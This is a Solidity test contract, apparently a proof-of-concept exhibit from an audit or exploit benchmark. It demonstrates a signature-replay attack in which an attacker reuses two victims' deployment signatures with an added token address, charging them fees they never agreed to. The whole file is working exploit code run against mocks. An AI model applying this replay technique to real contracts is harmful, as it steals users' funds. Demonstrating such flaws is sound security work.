// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";
import "../MockERC20.sol";

contract Exploit_225_L08b1_r2 is ExhibitHarness {
    uint256 constant PK1 = 0xA11CE;
    uint256 constant PK2 = 0xB0B;
    address constant ATTACKER = address(0xBEEF);

    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_victim_signature", 1);

        address victim1 = vm.addr(PK1);
        address victim2 = vm.addr(PK2);

        // normal setup: victims fund and approve the protocol
        _fundAndApprove(victim1);
        _fundAndApprove(victim2);

        // register before any funds move in the attack
        _victim(victim1);
        _victim(victim2);
        _attacker(ATTACKER);
        _protocol(address(blueprint));

        // admin setup: enable payment token and set create-agent cost
        _setupPayment();

        // attacker replays each victim's deployment signature with a tokenAddress,
        // forcing payment that the victim never signed for
        _replay(victim1, PK1, bytes32(uint256(0x1234)));
        _replay(victim2, PK2, bytes32(uint256(0x5678)));

        // both victims must have lost the create-agent cost (repeatable attack)
        assertEq(mockToken.balanceOf(victim1), 900e18, "victim1 should have paid");
        assertEq(mockToken.balanceOf(victim2), 900e18, "victim2 should have paid");
    }

    function _fundAndApprove(address victim) private {
        mockToken.mint(victim, 1000e18);
        vm.prank(victim);
        mockToken.approve(address(blueprint), type(uint256).max);
    }

    function _setupPayment() private {
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), 100e18);
    }

    function _replay(address victim, uint256 pk, bytes32 pid) private {
        string memory proposal = "proposal";
        string memory url = "https://example.com";
        bytes32 digest = blueprint.getRequestDeploymentDigest(pid, proposal, url);
        (uint8 v, bytes32 r, bytes32 s) = vm.sign(pk, digest);
        bytes memory sig = abi.encodePacked(r, s, v);

        vm.prank(ATTACKER);
        blueprint.createAgentWithTokenWithSig(pid, proposal, address(0), url, address(mockToken), sig);
    }
}
